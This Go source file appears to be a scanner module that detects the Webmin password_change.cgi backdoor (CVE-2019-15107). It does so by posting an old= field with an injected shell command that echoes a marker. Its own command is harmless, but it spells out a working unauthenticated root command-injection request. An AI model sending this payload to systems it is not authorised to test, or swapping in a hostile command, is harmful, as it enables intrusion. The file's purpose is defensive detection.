package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Webmin{}) }

const ruleWebminBackdoor = "app.webmin.cve-2019-15107"

// Webmin checks Webmin for CVE-2019-15107: releases 1.882 to 1.921 shipped
// with a backdoor planted in their build server's source, which runs the
// old= parameter of password_change.cgi as a shell command, without
// credentials, wherever password changes are allowed (and always in 1.890).
// It runs as root. Exploited widely (CISA KEV).
//
// On Webmin (its Server header, MiniServ/<version>; where the version
// doesn't rule it out), it posts password_change.cgi an old= whose command
// echoes a random marker and a product, for a user that doesn't exist: both
// in the page mean the backdoor ran it. Nothing else runs, and no password
// changes. Validated on 1.910 and 1.930 in test/labs/webmin.
type Webmin struct{}

func (Webmin) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.webmin",
		Name: "Webmin password_change.cgi backdoor (CVE-2019-15107)",
		Description: "On Webmin 1.882 to 1.921, posts password_change.cgi an old= whose command echoes a marker and a " +
			"product, for a user that doesn't exist: both in the page mean the backdoor runs commands. Nothing else runs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "webmin", "perl", "rce"},
		Rules:         []string{ruleWebminBackdoor},
	}
}

func webminAffected(v string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return true
	}
	lo, _ := versions.ParseVersion("1.882")
	hi, _ := versions.ParseVersion("1.921")
	return versions.Compare(pv, lo) >= 0 && versions.Compare(pv, hi) <= 0
}

func (Webmin) Run(ctx context.Context, env *engine.Env) error {
	version := ""
	for _, ex := range pages(env) {
		if s := ex.Response.Header.Get("Server"); strings.HasPrefix(s, "MiniServ/") {
			version = strings.TrimPrefix(s, "MiniServ/")
			break
		}
	}
	if version == "" {
		return nil
	}
	if !webminAffected(version) {
		env.Note("Webmin " + version + " is outside the backdoored releases (1.882 to 1.921): not tried")
		return nil
	}
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m) + "-"
	a, b := airflowFactor(), airflowFactor()
	cmd := fmt.Sprintf("echo %s$((%d*%d))", marker, a, b)
	form := url.Values{"user": {"yawast" + hex.EncodeToString(m[:3])}, "pam": {""}, "expired": {"2"},
		"old": {"yawast|" + cmd}, "new1": {"yawast"}, "new2": {"yawast"}}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/password_change.cgi"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(form.Encode()))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Referer", env.Target.ResolveReference(&url.URL{Path: "/session_login.cgi"}).String())
	req.Header.Set("Cookie", "redirect=1; testing=1; sid=x; sessiontest=1")
	ex, err := env.HTTP.Do(req)
	want := marker + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "old=yawast|" + cmd
	ev.Highlight = want
	ev.Data = map[string]string{"version": version, "shown": "the page held the marker and the product the old= command " +
		"echoed: the backdoor ran it (as root)"}
	env.Emit(finding.Finding{RuleID: ruleWebminBackdoor, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "old", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
